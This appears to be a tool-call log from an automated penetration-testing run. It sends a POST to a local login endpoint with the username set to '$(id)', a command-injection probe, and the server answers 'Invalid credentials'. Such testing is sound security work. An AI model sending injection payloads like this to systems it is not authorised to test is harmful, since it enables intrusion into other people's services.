# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6-3
- **Identifier**: cmdi_dollar_paren_test
- **Call ID**: 3JTpxzFxw6m7nVguUyOr23P1Qw0

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=$(id)&password=x&role=employee
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:5003/login
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/login)
[info] request packet (289 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 45

username=%24%28id%29&password=x&role=employee
[info] remote 127.0.0.1:5003 is open
[info] dns: 292ns, connect: 238.771µs, server: 5.130593ms, total: 16.17381ms
[info] response: HTTP/1.1 200 OK (body size: 113)
[info] response packet [size:279] saved to /home/djx/yakit-projects/temp/http-response-2980831369.txt
[info] response packet (279 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:32:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 113

{
  "message": "Invalid credentials. If you are admin go to admin login",
  "redirect": "",
  "success": false
}

``````````

## STDERR

(empty)
